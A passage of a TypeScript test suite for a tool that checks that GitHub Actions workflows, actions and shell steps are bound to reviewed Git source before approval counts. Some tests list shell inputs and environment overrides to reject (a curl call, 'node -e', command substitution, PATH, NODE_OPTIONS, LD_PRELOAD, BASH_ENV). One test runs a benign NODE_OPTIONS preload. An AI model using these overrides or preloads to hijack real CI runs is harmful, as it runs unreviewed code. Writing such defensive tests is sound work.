  expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
});

it.each(['repository ID', 'unit tree', 'missing unit', 'unit mode', 'source digest', 'aggregate source bytes'] as const)(
  'publisher-inventory-C25: independently authenticated executable source rejects changed %s', async fault => {
    const f = fixture(), unit = f.document.units.find(u => u.id === 'shell-ci')!, original = f.request.getMockImplementation()!;
    if (fault === 'unit tree') unit.tree = 'f'.repeat(40);
    if (fault === 'missing unit') unit.path = 'missing.js';
    if (fault === 'unit mode') unit.mode = '100755';
    if (fault === 'source digest') unit.contentSha256 = '0'.repeat(64);
    f.seal();
    f.request.mockImplementation(async (route, p) => {
      const result = await original(route, p);
      if (fault === 'repository ID' && route === 'GET /repos/{owner}/{repo}') return { data: { ...(result.data as object), id: 999 } };
      if (fault === 'aggregate source bytes' && route.endsWith('/git/trees/{tree_sha}')) {
        const tree = result.data as { tree: { type: string; sha: string }[] };
        return { data: { ...tree, tree: tree.tree.map(entry => entry.type === 'blob' && entry.sha === unit.blob
          ? { ...entry, size: 100_000_001 } : entry) } };
      }
      return result;
    });
    await expect(f.inspect()).rejects.toMatchObject({ reason: fault === 'aggregate source bytes' ? 'unresolved-closure' : 'binding-mismatch' });
    expect(f.request.mock.calls.some(([r]) => r.endsWith('/reviews'))).toBe(false);
  });
it.each([
  ['scalar workflow', 'true\n'], ['malformed YAML', 'jobs: [\n'], ['no jobs', 'on: push\n'], ['empty jobs', 'jobs: {}\n'],
  ['non-object job', 'jobs: {inspect: false}\n'], ['no job steps', 'jobs: {inspect: {}}\n'],
  ['container', 'jobs: {inspect: {container: image, steps: []}}\n'], ['environment', 'jobs: {inspect: {environment: production, steps: []}}\n'],
  ['services', 'jobs: {inspect: {services: {}, steps: []}}\n'], ['job defaults', 'jobs: {inspect: {defaults: {}, steps: []}}\n'],
  ['workflow defaults', 'defaults: {}\njobs: {inspect: {steps: []}}\n'], ['job secrets', 'jobs: {inspect: {secrets: inherit, steps: []}}\n'],
  ['invalid environment scope', 'env: []\njobs: {inspect: {steps: []}}\n'],
  ['invalid input name', 'env: {"invalid/name": value}\njobs: {inspect: {steps: []}}\n'],
  ['object input', 'env: {MODE: {nested: value}}\njobs: {inspect: {steps: []}}\n'],
  ['incomplete expression', 'env: {MODE: "${{ vars.MODE"}\njobs: {inspect: {steps: []}}\n'],
  ['cyclic metadata', 'extra: &cycle {again: *cycle}\njobs: {inspect: {steps: []}}\n'],
  ['implicit YAML merge', 'extra: &base {steps: []}\njobs: {inspect: {"<<": *base}}\n'],
  ['missing run and uses', 'jobs: {inspect: {steps: [{}]}}\n'],
  ['ambiguous run and uses', 'jobs: {inspect: {steps: [{run: "printf ok", uses: ./action}]}}\n'],
  ['non-object step', 'jobs: {inspect: {steps: [false]}}\n'], ['non-string run', 'jobs: {inspect: {steps: [{run: 1}]}}\n'],
  ['unsupported shell', 'jobs: {inspect: {steps: [{run: "printf ok", shell: pwsh}]}}\n'],
  ['unresolved working directory', 'jobs: {inspect: {steps: [{run: "printf ok", working-directory: elsewhere}]}}\n'],
  ['expression in shell', 'jobs: {inspect: {steps: [{run: "${{ inputs.command }}"}]}}\n'],
  ['missing variable selector', 'env: {MODE: "${{ vars.MODE }}"}\njobs: {inspect: {steps: []}}\n'],
])('publisher-inventory-C49: unsupported workflow execution remains unresolved: %s', async (_name, workflow) => {
  const f = fixture({ workflow });
  if (workflow.includes('vars.MODE')) {
    const original = f.request.getMockImplementation()!;
    f.request.mockImplementation((route, p) => route.endsWith('/actions/organization-variables') || route.endsWith('/actions/variables')
      ? Promise.resolve({ data: { total_count: 0, variables: [] } }) : original(route, p));
  }
  await expect(f.inspect()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  if (workflow.includes('vars.MODE')) {
    // Malformed interpolation is rejected before it can introduce a supported
    // execution dependency. A complete selector still needs both collections.
    const needsVariables = _name === 'missing variable selector';
    expect(f.request.mock.calls.some(([route]) => route.endsWith('/actions/organization-variables'))).toBe(needsVariables);
    expect(f.request.mock.calls.some(([route]) => route.endsWith('/actions/variables'))).toBe(needsVariables);
  }
  expect(f.request.mock.calls.some(([r]) => r.endsWith('/reviews'))).toBe(false);
});
it.each(['node20', 'node24'])('publisher-inventory-C28: complete %s pre/main/post source bindings are inspected', async using => {
  const f = fixture({ workflow: `on: push\njobs:\n  inspect:\n    steps:\n      - uses: owner/project/action@${'1'.repeat(40)}\n`,
    programs: [{ id: 'action', path: 'action/action.yaml', kind: 'action',
      content: `name: Fixture\nruns:\n  using: ${using}\n  main: ./main.js\n  pre: pre.js\n  post: post.js\n` },
    ...(['main', 'pre', 'post'] as const).map(role => ({ id: role, path: `action/${role}.js`, kind: 'node-entrypoint' as const, content: `console.log('${role}');\n` }))],
    edges: [{ from: 'workflow-ci', to: 'action', role: 'uses:inspect:1' },
      ...['main', 'pre', 'post'].map(role => ({ from: 'action', to: role, role }))] });
  await expect(f.inspectComplete()).resolves.toMatchObject({ inspection: { installation: { inventoryReview: { approvals: [{ actorId: 17 }] } } } });
  const blobs = f.request.mock.calls.filter(([r]) => r.endsWith('/git/blobs/{file_sha}')).map(([, p]) => p.file_sha);
  for (const role of ['main', 'pre', 'post']) expect(blobs).toContain(f.document.units.find(u => u.id === role)!.blob);
});
it.each([
  ['missing runs', 'name: Fixture\n'], ['non-object runs', 'runs: []\n'], ['unsupported runtime', 'runs: {using: docker, image: Dockerfile}\n'],
  ['non-string entrypoint', 'runs: {using: node24, main: 7}\n'], ['absolute entrypoint', 'runs: {using: node24, main: /main.js}\n'],
  ['escaping entrypoint', 'runs: {using: node24, main: ../../main.js}\n'],
  ['composite without steps', 'runs: {using: composite}\n'],
])('publisher-inventory-C28: malformed or unsupported Action execution blocks: %s', async (name, content) => {
  const f = fixture({ workflow: `on: push\njobs:\n  inspect:\n    steps:\n      - uses: owner/project/action@${'1'.repeat(40)}\n`,
    programs: [{ id: 'action', path: 'action/action.yml', kind: name === 'composite without steps' ? 'composite-action' : 'action', content }],
    edges: [{ from: 'workflow-ci', to: 'action', role: 'uses:inspect:1' }] });
  await expect(f.inspect()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  expect(f.request.mock.calls.some(([r]) => r.endsWith('/reviews'))).toBe(false);
});
it.each(["import { createHash } from 'node:crypto'; export const stable = true;\n",
  "const path = require('path'); module.exports = path.basename('controlled');\n"])(
  'publisher-inventory-C27: reviewed source may use a supported static native module without inventing another code unit', async content => {
    await expect(nodeAction(content).inspect()).resolves.toMatchObject({ approvals: [{ actorId: 17 }] });
  });
it.each(['valid JSON', 'undeclared executable data', 'cyclic program'] as const)(
  'publisher-inventory-C27: transitive module interpretation is complete for %s', async scenario => {
    const json = scenario !== 'cyclic program', path = json ? 'action/flags.' + (scenario === 'valid JSON' ? 'json' : 'txt') : 'action/helper.js';
    const main = json ? `const flags = require('./${path.split('/').at(-1)}'); module.exports = flags.enabled;\n` : "require('./helper.js');\n";
    const f = fixture({ workflow: `on: push\njobs:\n  inspect:\n    steps:\n      - uses: owner/project/action@${'1'.repeat(40)}\n`,
      programs: [{ id: 'action', path: 'action/action.yml', kind: 'action', content: 'runs: {using: node24, main: main.js}\n' },
        { id: 'main', path: 'action/main.js', kind: 'node-entrypoint', content: main },
        { id: 'data', path, kind: json ? 'data-file' : 'node-entrypoint', content: json ? '{"enabled":true}\n' : "require('./main.js');\n" }],
      edges: [{ from: 'workflow-ci', to: 'action', role: 'uses:inspect:1' }, { from: 'action', to: 'main', role: 'main' },
        { from: 'main', to: 'data', role: 'import:1' }, ...(json ? [] : [{ from: 'data', to: 'main', role: 'import:1' }])] });
    if (scenario === 'valid JSON') await expect(f.inspect()).resolves.toMatchObject({ approvals: [{ actorId: 17 }] });
    else { await expect(f.inspect()).rejects.toMatchObject({ reason: 'unresolved-closure' }); expect(f.request.mock.calls.some(([r]) => r.endsWith('/reviews'))).toBe(false); }
  });
it.each(['$GITHUB_ACTION_PATH', '${{ github.action_path }}'])(
  'publisher-inventory-C27: a composite %s shell callee remains source-bound through recursion and literal operators', async actionPath => {
    const action = `runs:\n  using: composite\n  steps:\n    - run: bash "${actionPath}/helper.sh"\n      shell: bash\n`;
    const f = fixture({ workflow: `on: push\njobs:\n  inspect:\n    steps:\n      - uses: owner/project/action@${'1'.repeat(40)}\n`,
      programs: [{ id: 'action', path: 'action/action.yml', kind: 'composite-action', content: action },
        { id: 'inline', path: 'action/action.yml', kind: 'shell-program', content: action },
        { id: 'helper', path: 'action/helper.sh', kind: 'shell-program', content: 'printf ok && echo done || false; : # controlled comment\n' }],
      edges: [{ from: 'workflow-ci', to: 'action', role: 'uses:inspect:1' },
        { from: 'action', to: 'inline', role: 'run:composite:1' }, { from: 'inline', to: 'helper', role: 'program:1' }] });
    await expect(f.inspectComplete()).resolves.toMatchObject({ inspection: { installation: { inventoryReview: { approvals: [{ actorId: 17 }] } } } });
    f.document.edges = f.document.edges.filter(edge => edge.role !== 'program:1'); f.seal();
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
    expect(f.request.mock.calls.every(([r]) => r.startsWith('GET '))).toBe(true);
  });
it.each([
  ['unknown command', 'curl controlled.invalid'], ['interpreter flag', 'node -e "void 0"'],
  ['unsafe program path', 'node /outside/program.js'], ['unbound workspace', 'node ./program.js'],
  ['unknown environment', 'printf "$UNBOUND"'], ['parameter substitution', 'printf "${MODE:-value}"'],
  ['command substitution', 'printf "$(echo value)"'], ['backtick command', 'printf "`echo value`"'],
  ['line continuation', 'printf \\\nvalue'], ['unresolved shell expression', 'printf "${{ env.MODE }}"'],
])('publisher-inventory-C49: shell execution rejects %s without reaching review authority', async (_name, command) => {
  const f = fixture({ workflow: `on: push\njobs:\n  inspect:\n    steps:\n      - run: ${JSON.stringify(command)}\n` });
  await expect(f.inspect()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  expect(f.request.mock.calls.some(([r]) => r.endsWith('/reviews'))).toBe(false);
});
it.each(['PATH', 'NODE_OPTIONS', 'BASH_ENV', 'LD_PRELOAD', 'DYLD_INSERT_LIBRARIES'])(
  'publisher-inventory-C49: shell runtime override %s prevents a false source-closure claim', async name => {
    const f = fixture({ workflow: `on: push\nenv: ${JSON.stringify({ [name]: 'controlled' })}\njobs:\n  inspect:\n    steps:\n      - run: printf ok\n` });
    // The input fingerprint is deliberately absent: a runtime override must
    // stop before a seemingly self-consistent input document could authorize it.
    await expect(f.inspect()).rejects.toMatchObject({ reason: 'unresolved-closure' });
    expect(f.request.mock.calls.some(([r]) => r.endsWith('/reviews'))).toBe(false);
  });
it('publisher-inventory-C30: a Node runtime preload outside the reviewed Git graph cannot become compatible inventory', async () => {
  const directory = await mkdtemp(join(tmpdir(), 'publisher-node-preload-'));
  try {
    const preload = join(directory, 'unbound-preload.cjs'), entry = join(directory, 'reviewed-entry.cjs');
    await writeFile(preload, 'process.stdout.write("controlled-preload:");\n');
    const program = 'console.log("reviewed-entry");\n'; await writeFile(entry, program);
    const options = `--require ${JSON.stringify(preload)}`;
    // The actual local interpreter runs this authored preload before the exact
    // authored entrypoint. This is a controlled oracle, not inspection execution.
    expect(execFileSync(process.execPath, [entry], { cwd: directory, encoding: 'utf8',
      env: { NODE_OPTIONS: options, ...(process.env.SystemRoot ? { SystemRoot: process.env.SystemRoot } : {}) } }))
      .toBe('controlled-preload:reviewed-entry\n');
    const withoutPreload = nodeAction(program);
    await expect(withoutPreload.inspectComplete()).resolves.toMatchObject({
      inspection: { installation: { inventoryReview: { approvals: [{ actorId: 17 }] } } } });
    const f = nodeAction(program, undefined, `env: ${JSON.stringify({ NODE_OPTIONS: options })}\n`);
    const unit = f.document.units.find(u => u.id === 'workflow-ci')!;
    const anchor = { workflow: workflowPath, job: '', step: 0, input: 'env:NODE_OPTIONS', origin: 'workflow-env' as const };
    f.document.inputs.push({ id: publisherInventorySha256(anchor), ...anchor, sourceFingerprint: publisherInventorySha256({
      kind: 'publisher-inventory-input-source', source: { repositoryId: unit.repositoryId, commit: unit.commit,
        path: unit.path, contentSha256: unit.contentSha256 }, definition: options,
      effectiveEnvironment: { NODE_OPTIONS: options }, callerInputs: {}, variables: {} }) }); f.seal();
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
    expect(f.request.mock.calls.some(([r]) => r.endsWith('/reviews'))).toBe(false);
  } finally { await rm(directory, { recursive: true, force: true }); }
});
it('publisher-inventory-C30: a nested literal Action default binds the effective caller input at its actual execution anchor', async () => {
  const definition = '${{ inputs.mode }}';
  const outer = `inputs:\n  mode:\n    default: controlled-default\nruns:\n  using: composite\n  steps:\n    - uses: owner/project/inner@${'1'.repeat(40)}\n      with:\n        mode: ${definition}\n`;
  const f = fixture({ workflow: `on: push\njobs:\n  inspect:\n    steps:\n      - uses: owner/project/outer@${'1'.repeat(40)}\n`,
    programs: [{ id: 'outer', path: 'outer/action.yml', kind: 'composite-action', content: outer },
      { id: 'inner', path: 'inner/action.yml', kind: 'action', content: 'runs: {using: node24, main: main.js}\n' },
      { id: 'main', path: 'inner/main.js', kind: 'node-entrypoint', content: 'module.exports = process.env.INPUT_MODE;\n' }],
    edges: [{ from: 'workflow-ci', to: 'outer', role: 'uses:inspect:1' }, { from: 'outer', to: 'inner', role: 'uses:composite:1' },
      { from: 'inner', to: 'main', role: 'main' }] });
  const unit = f.document.units.find(u => u.id === 'outer')!;
  for (const record of [{ job: 'inspect', step: 1, origin: 'default' as const, definition: 'controlled-default', callerInputs: {} },
    { job: `${hash('/workflow-ci/uses:inspect:1').slice(0, 32)}:composite`, step: 1, origin: 'literal' as const, definition,
      callerInputs: { mode: 'controlled-default' } }]) {
    const anchor = { workflow: workflowPath, job: record.job, step: record.step, input: 'with:mode', origin: record.origin };
    f.document.inputs.push({ id: publisherInventorySha256(anchor), ...anchor, sourceFingerprint: publisherInventorySha256({
      kind: 'publisher-inventory-input-source', source: { repositoryId: unit.repositoryId, commit: unit.commit,
        path: unit.path, contentSha256: unit.contentSha256 }, definition: record.definition,
      effectiveEnvironment: {}, callerInputs: record.callerInputs, variables: {} }) });
  }
  f.seal(); await expect(f.inspectComplete()).resolves.toMatchObject({ inspection: { installation: { inventoryReview: { approvals: [{ actorId: 17 }] } } } });
  f.document.inputs[1].sourceFingerprint = '0'.repeat(64); f.seal();
  await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'binding-mismatch' });
});
it('publisher-inventory-C02: the independent adapter itself cannot promote a legacy proposal into review authority', async () => {
  const f = fixture(), legacy = setupPublisherFixture().proposal;
  await expect(new SetupPublisherInventoryReviewAdapter(f.transport).inspect(legacy, f.observed, 'controlled-fixture'))
    .rejects.toMatchObject({ reason: 'review-required' });
  expect(f.request).not.toHaveBeenCalled();
});
it.each(['absent document', 'noncanonical document mode', 'digest changed', 'permission unavailable'] as const)(
  'publisher-inventory-C50: selected evidence cannot grant authority after %s', async fault => {
    const f = fixture(), original = f.request.getMockImplementation()!;
    if (fault === 'absent document') f.commits.set(head, f.commits.get(evidenceBase)!);
    if (fault === 'digest changed') f.locator.documentSha256 = '0'.repeat(64);
    f.request.mockImplementation(async (route, p) => {
      if (fault === 'permission unavailable' && route.endsWith('/permission')) throw { status: 403 };
      const result = await original(route, p);
      if (fault === 'noncanonical document mode' && route.endsWith('/git/trees/{tree_sha}')) {
        const tree = result.data as { tree: { path: string }[] };
        return { data: { ...tree, tree: tree.tree.map(entry => entry.path === 'bugbot-publisher-inventory-review.json'
          ? { ...entry, mode: '100755' } : entry) } };
      }
      return result;
    });
    await expect(f.inspect()).rejects.toMatchObject({ reason: fault === 'digest changed' ? 'binding-mismatch' : 'review-unavailable' });
    expect(f.request.mock.calls.every(([r]) => r.startsWith('GET '))).toBe(true);
  });

it('publisher-inventory-C13: rejects another repository evidence head before reading its document', async () => {
  const f = fixture(); (f.pull.head as { repo: { id: number } }).repo.id = 999;
  await expect(f.inspect()).rejects.toMatchObject({ reason: 'review-unavailable' });
  expect(f.request).toHaveBeenCalledTimes(1);
});
it('publisher-inventory-C19: reads decisive reviews after page one and rejects exhausted pagination', async () => {
  const f = fixture(), pending = (id: number) => ({ id, user: { id: 18, login: 'pending-reviewer', type: 'User' }, state: 'PENDING',
    submitted_at: null, commit_id: null, body: null });
  f.setReviews([...Array.from({ length: 100 }, (_, i) => pending(i + 1)), { id: 101, user: { id: 17, login: 'reviewer', type: 'User' },
    state: 'APPROVED', submitted_at: '2026-11-28T00:00:00Z', commit_id: head, body: marker(f.document) }]);
  await expect(f.inspect()).resolves.toMatchObject({ approvals: [{ reviewId: 101, actorId: 17 }] });
  expect(f.request.mock.calls.filter(([r]) => r.endsWith('/reviews')).map(([, p]) => p.page)).toEqual([1, 2]);
  f.request.mockClear(); f.setReviews(Array.from({ length: 1000 }, (_, i) => pending(i + 1)));
  await expect(f.inspect()).rejects.toMatchObject({ reason: 'review-unavailable' });
  expect(f.request.mock.calls.filter(([r]) => r.endsWith('/reviews'))).toHaveLength(10);
  expect(f.request.mock.calls.some(([r]) => r.endsWith('/permission'))).toBe(false);
});
it('publisher-inventory-C23: authenticates actual complete Git source and an independent purpose-bound review', async () => {
  const f = fixture(), fact = await f.inspect();
  expect(fact).toMatchObject({ ...f.locator, base: evidenceBase, workflowSetSha256: f.document.workflowSetSha256,
    workflows: [{ path: workflowPath, disposition: 'non-producer' }], approvals: [{ reviewId: 101, actorId: 17, actorLogin: 'reviewer' }] });
  expect(fact.base).not.toBe(f.document.destination.head);
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
  expect(JSON.stringify(fact)).not.toContain('private-inventory-fixture');
  expect(Object.isFrozen(fact)).toBe(true);
});
it('publisher-inventory-C24: a missing workflow prevents a partial evidence document from establishing authority', async () => {
  const f = fixture(); f.document.workflows = []; f.document.workflowSetSha256 = publisherInventoryWorkflowSetSha256([]); f.seal();
  await expect(f.inspect()).rejects.toMatchObject({ reason: 'binding-mismatch' });
  expect(f.request.mock.calls.some(([r]) => r.endsWith('/reviews'))).toBe(false);
});
it('publisher-inventory-C25: an added observed workflow invalidates the former complete inventory', async () => {
  const f = fixture(); f.observed.workflows.push({ path: '.github/workflows/new.yml', mode: '100644', content: 'jobs: {}\n' });
  await expect(f.inspect()).rejects.toMatchObject({ reason: 'binding-mismatch' });
});
it('publisher-inventory-C26: changed workflow mode and bytes both invalidate the source-bound document', async () => {
  for (const change of [{ mode: '100755' }, { content: 'jobs: {}\n' }]) {
    const f = fixture(); Object.assign(f.observed.workflows[0], change);
    await expect(f.inspect()).rejects.toMatchObject({ reason: 'binding-mismatch' });
  }
});
it('publisher-inventory-C27: a transitive action cannot disappear behind a reviewed workflow hash', async () => {
  const f = fixture({ workflow: `on: push\njobs:\n  inspect:\n    steps:\n      - uses: owner/action@${'a'.repeat(40)}\n` });
  await expect(f.inspect()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  expect(f.request.mock.calls.some(([r]) => r.endsWith('/reviews'))).toBe(false);
});
it('publisher-inventory-C27: actual complete reader binds a pinned external reusable workflow and its inline program', async () => {
  const commit = 'a'.repeat(40), path = '.github/workflows/reusable.yml';
  const reusable = fixturePosixShells('on:\n  workflow_call: {}\njobs:\n  child:\n    steps:\n      - run: printf ok\n');
  const f = fixture({ workflow: `on: push\njobs:\n  inspect:\n    uses: owner/reuse/${path}@${commit}\n`,
    programs: [{ id: 'reusable', path, kind: 'reusable-workflow', content: reusable },
      { id: 'reusable-shell', path, kind: 'shell-program', content: reusable }],
    edges: [{ from: 'workflow-ci', to: 'reusable', role: 'uses:inspect' },
      { from: 'reusable', to: 'reusable-shell', role: 'run:child:1' }] });
  // Keep external workflow bytes out of the destination's complete workflow
  // set. Both repositories are authenticated independently by the real reader.
  f.files.delete(path);
  const targetTree = f.retain(f.files), externalTree = f.retain(new Map([[path, reusable]]));
  f.commits.set(f.proposal.destination.head, targetTree); f.commits.set(commit, externalTree);
  f.document.destination.tree = f.observed.tree = targetTree;
  for (const unit of f.document.units) {
    if (!unit.id.startsWith('reusable')) unit.tree = targetTree;
    else Object.assign(unit, { repository: 'owner/reuse', repositoryId: 71, commit, tree: externalTree });
  }
  f.seal(); const original = f.request.getMockImplementation()!;
  f.request.mockImplementation(async (route, parameters) => {
    if (parameters.owner !== 'owner' || parameters.repo !== 'reuse') return original(route, parameters);
    if (route === 'GET /repos/{owner}/{repo}') return { data: { id: 71, full_name: 'owner/reuse' } };
    return original(route, { ...parameters, repo: 'project' });
  });
  const snapshot = await f.inspectComplete();
  expect(snapshot.inspection.installation.publisher).toEqual({ kind: 'absent', paths: [] });
  expect(planSetupPublisherInstallation(f.proposal, snapshot.inspection, '11111111-1111-4111-8111-111111111111').status).toBe('review');
  expect(f.request.mock.calls.some(([route, p]) => p.repo === 'reuse' && route.endsWith('/git/blobs/{file_sha}'))).toBe(true);
  f.document.edges = f.document.edges.filter(edge => edge.from !== 'reusable'); f.seal();
  await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  expect(f.request.mock.calls.every(([r]) => r.startsWith('GET '))).toBe(true);
});
it('publisher-inventory-C28: missing pre and post bindings reject a main-only JS action inventory', async () => {
  for (const role of ['pre', 'post']) {
    const f = fixture({ workflow: `on: push\njobs:\n  inspect:\n    steps:\n      - uses: owner/project/action@${'1'.repeat(40)}\n`,
      programs: [{ id: 'action', path: 'action/action.yml', kind: 'action', content: `name: Fixture\nruns:\n  using: node24\n  main: main.js\n  ${role}: ${role}.js\n` },
        { id: 'main', path: 'action/main.js', kind: 'node-entrypoint', content: 'console.log("main");\n' }],
      edges: [{ from: 'workflow-ci', to: 'action', role: 'uses:inspect:1' }, { from: 'action', to: 'main', role: 'main' }] });
    await expect(f.inspect()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  }
});
function orderedWorkspaceFixture(options: {
  checkouts: readonly { ref: string; path?: string; clean?: boolean | string }[];
  checkoutCoordinates?: readonly string[];
  checkoutActionPins?: readonly string[];
  mode?: 'action' | 'shell' | 'import';
  binding?: 'base' | 'replacement';
  localDirectory?: string;
  localUsesPath?: string;
  runner?: string;
  replacementActionAtRoot?: boolean;
  recursiveOwner?: 'workspace' | 'external' | 'self';
  localSource?: 'external' | 'self';
  post?: boolean;
  postImport?: boolean;
  afterCheckout?: { ref: string; path?: string };
  restoreCheckout?: boolean;
}) {
  const baseRef = '1'.repeat(40), replacement = '4'.repeat(40), checkoutRef = '9'.repeat(40);
  const mode = options.mode ?? 'action', localDirectory = options.localDirectory ?? 'local';
  const checkoutManifest = 'runs:\n  using: node24\n  main: main.js\n';
  const recursive = options.recursiveOwner !== undefined;
  const localManifest = recursive ? 'runs:\n  using: composite\n  steps:\n    - run: bash vendor/script.sh\n      shell: bash\n'
    : checkoutManifest + (options.post ? '  post: post.js\n' : '');
  const script = 'node "$GITHUB_ACTION_PATH/helper.js"\n';
  const localSource = options.recursiveOwner ?? options.localSource;
  const laterCheckouts = [...(options.afterCheckout ? [options.afterCheckout] : []),
    ...(options.restoreCheckout ? [{ ref: baseRef }] : [])];
  const localReference = localSource === 'external' ? `owner/project/${localDirectory}@${baseRef}`
    : localSource === 'self' ? `$/${localDirectory}` : `./${options.localUsesPath ?? localDirectory}`;
  const workflow = 'on: push\njobs:\n  inspect:\n' + (options.runner ? `    runs-on: ${JSON.stringify(options.runner)}\n` : '')
    + '    steps:\n' + options.checkouts.map((value, index) =>
    `      - uses: ${options.checkoutCoordinates?.[index] ?? 'actions/checkout'}@${options.checkoutActionPins?.[index] ?? checkoutRef}\n        with: ${JSON.stringify(value)}\n`).join('')
    + (mode === 'shell' ? '      - run: bash vendor/script.sh\n' : `      - uses: ${localReference}\n`)
    + laterCheckouts.map((value, index) => `      - uses: ${options.checkoutCoordinates?.[options.checkouts.length + index] ?? 'actions/checkout'}@${options.checkoutActionPins?.[options.checkouts.length + index] ?? checkoutRef}\n        with: ${JSON.stringify(value)}\n`).join('');
  const programs: { id: string; path: string; kind: SetupPublisherInventoryUnitKind; content: string }[] = [
    { id: 'checkout', path: '.fixture-checkout/action.yml', kind: 'action', content: checkoutManifest },
    { id: 'checkout-main', path: '.fixture-checkout/main.js', kind: 'node-entrypoint', content: 'console.log("checkout source fixture");\n' },
    ...(mode === 'shell' ? [
      { id: 'inline', path: workflowPath, kind: 'shell-program' as const, content: workflow },
      { id: 'script', path: 'vendor/script.sh', kind: 'shell-program' as const, content: 'printf BASE_DECOY\n' },
    ] : recursive ? [
      { id: 'local', path: `${localDirectory}/action.yml`, kind: 'composite-action' as const, content: localManifest },
      { id: 'inline-local', path: `${localDirectory}/action.yml`, kind: 'shell-program' as const, content: localManifest },
      { id: 'script', path: 'script.sh', kind: 'shell-program' as const, content: script },
      { id: 'helper', path: `${localDirectory}/helper.js`, kind: 'node-entrypoint' as const, content: 'console.log("BOUND_ACTION_HELPER");\n' },
    ] : [
      { id: 'local', path: `${localDirectory}/action.yml`, kind: 'action' as const, content: localManifest },
      { id: 'local-main', path: `${localDirectory}/main.js`, kind: 'node-entrypoint' as const,
        content: mode === 'import' ? "require('./nested/helper.js');\n" : 'console.log("BASE");\n' },
      ...(options.post ? [{ id: 'local-post', path: `${localDirectory}/post.js`, kind: 'node-entrypoint' as const,
        content: options.postImport ? "require('./nested/helper.js');\n" : 'console.log("BOUND_POST");\n' }] : []),
      ...(mode === 'import' || options.postImport ? [{ id: 'helper', path: `${localDirectory}/nested/helper.js`, kind: 'node-entrypoint' as const,
        content: 'console.log("BASE_DECOY");\n' }] : []),
    ]),
  ];
  const finalStep = options.checkouts.length + 1;
  const edges = [
    ...options.checkouts.map((_, index) => ({ from: 'workflow-ci', to: 'checkout', role: `uses:inspect:${index + 1}` })),
    { from: 'checkout', to: 'checkout-main', role: 'main' },
    ...laterCheckouts.map((_, index) => ({ from: 'workflow-ci', to: 'checkout', role: `uses:inspect:${finalStep + index + 1}` })),
    ...(mode === 'shell' ? [{ from: 'workflow-ci', to: 'inline', role: `run:inspect:${finalStep}` },
      { from: 'inline', to: 'script', role: 'program:1' }]
      : recursive ? [{ from: 'workflow-ci', to: 'local', role: `uses:inspect:${finalStep}` },
        { from: 'local', to: 'inline-local', role: 'run:composite:1' },
        { from: 'inline-local', to: 'script', role: 'program:1' },
        { from: 'script', to: 'helper', role: 'program:1' }]
        : [{ from: 'workflow-ci', to: 'local', role: `uses:inspect:${finalStep}` },
        { from: 'local', to: 'local-main', role: 'main' },
        ...(options.post ? [{ from: 'local', to: 'local-post', role: 'post' }] : []),
        ...(options.postImport ? [{ from: 'local-post', to: 'helper', role: 'import:1' }] : []),
        ...(mode === 'import' ? [{ from: 'local-main', to: 'helper', role: 'import:1' }] : [])]),
  ];
  const f = fixture({ workflow, programs, edges });
  const checkoutTree = f.retain(new Map([['action.yml', checkoutManifest], ['main.js', programs[1].content]]));
  f.commits.set(checkoutRef, checkoutTree);
  for (const unit of f.document.units.filter(unit => unit.id === 'checkout' || unit.id === 'checkout-main')) {
    unit.path = unit.id === 'checkout' ? 'action.yml' : 'main.js';
    unit.repository = 'actions/checkout'; unit.repositoryId = 71; unit.commit = checkoutRef; unit.tree = checkoutTree;
  }
  const replacementFiles = new Map(f.files);
  replacementFiles.set(`${localDirectory}/main.js`, 'console.log("REPLACEMENT");\n');
  replacementFiles.set('action.yml', checkoutManifest);
  replacementFiles.set('main.js', 'console.log("REPLACEMENT");\n');
  replacementFiles.set('script.sh', recursive ? script : 'printf REPLACEMENT\n');
  replacementFiles.set('helper.js', 'console.log("UNREVIEWED_REPLACEMENT");\n');
  const replacementTree = f.retain(replacementFiles); f.commits.set(replacement, replacementTree);
  if (recursive) {
    const unit = f.document.units.find(unit => unit.id === 'script')!;
    unit.commit = replacement; unit.tree = replacementTree;
  }
  if (options.binding === 'replacement') {
    for (const unit of f.document.units.filter(unit => mode === 'shell' ? unit.id === 'script' : ['local', 'local-main'].includes(unit.id))) {
      if (mode === 'shell') unit.path = 'script.sh';
      else if (options.replacementActionAtRoot) unit.path = unit.path.slice(localDirectory.length + 1);
      const content = replacementFiles.get(unit.path)!;
      unit.commit = replacement; unit.tree = replacementTree; unit.blob = blob(content); unit.contentSha256 = hash(content);
    }
  }
  const source = f.document.units.find(unit => unit.id === 'workflow-ci')!;
  [...options.checkouts.map((values, index) => ({ values, step: index + 1 })),
    ...laterCheckouts.map((values, index) => ({ values, step: finalStep + index + 1 }))].forEach(({ values, step }) => Object.entries(values).forEach(([name, definition]) => {
    const anchor = { workflow: workflowPath, job: 'inspect', step, input: `with:${name}`, origin: 'literal' as const };
    f.document.inputs.push({ id: publisherInventorySha256(anchor), ...anchor, sourceFingerprint: publisherInventorySha256({
      kind: 'publisher-inventory-input-source', source: { repositoryId: source.repositoryId, commit: source.commit,
        path: source.path, contentSha256: source.contentSha256 }, definition, effectiveEnvironment: {}, callerInputs: {}, variables: {} }) });
  }));
  const original = f.request.getMockImplementation()!;
  f.request.mockImplementation(async (route, parameters) => {
    if (parameters.owner !== 'actions' || parameters.repo !== 'checkout') return original(route, parameters);
    if (route === 'GET /repos/{owner}/{repo}') return { data: { id: 71, full_name: 'actions/checkout' } };
    return original(route, { ...parameters, owner: 'owner', repo: 'project' });
  });
  f.seal();
  return { ...f, baseRef, replacement };
}

it('publisher-inventory-C29: a later root checkout cannot execute an older reviewed local action', async () => {
  const f = orderedWorkspaceFixture({ checkouts: [{ ref: '1'.repeat(40) }, { ref: '4'.repeat(40) }] });
  await expect(f.inspect()).rejects.toMatchObject({ reason: expect.stringMatching(/^(?:binding-mismatch|unresolved-closure)$/u) });
  expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
});
it('publisher-inventory-C29: a later root checkout binds the replacement action source', async () => {
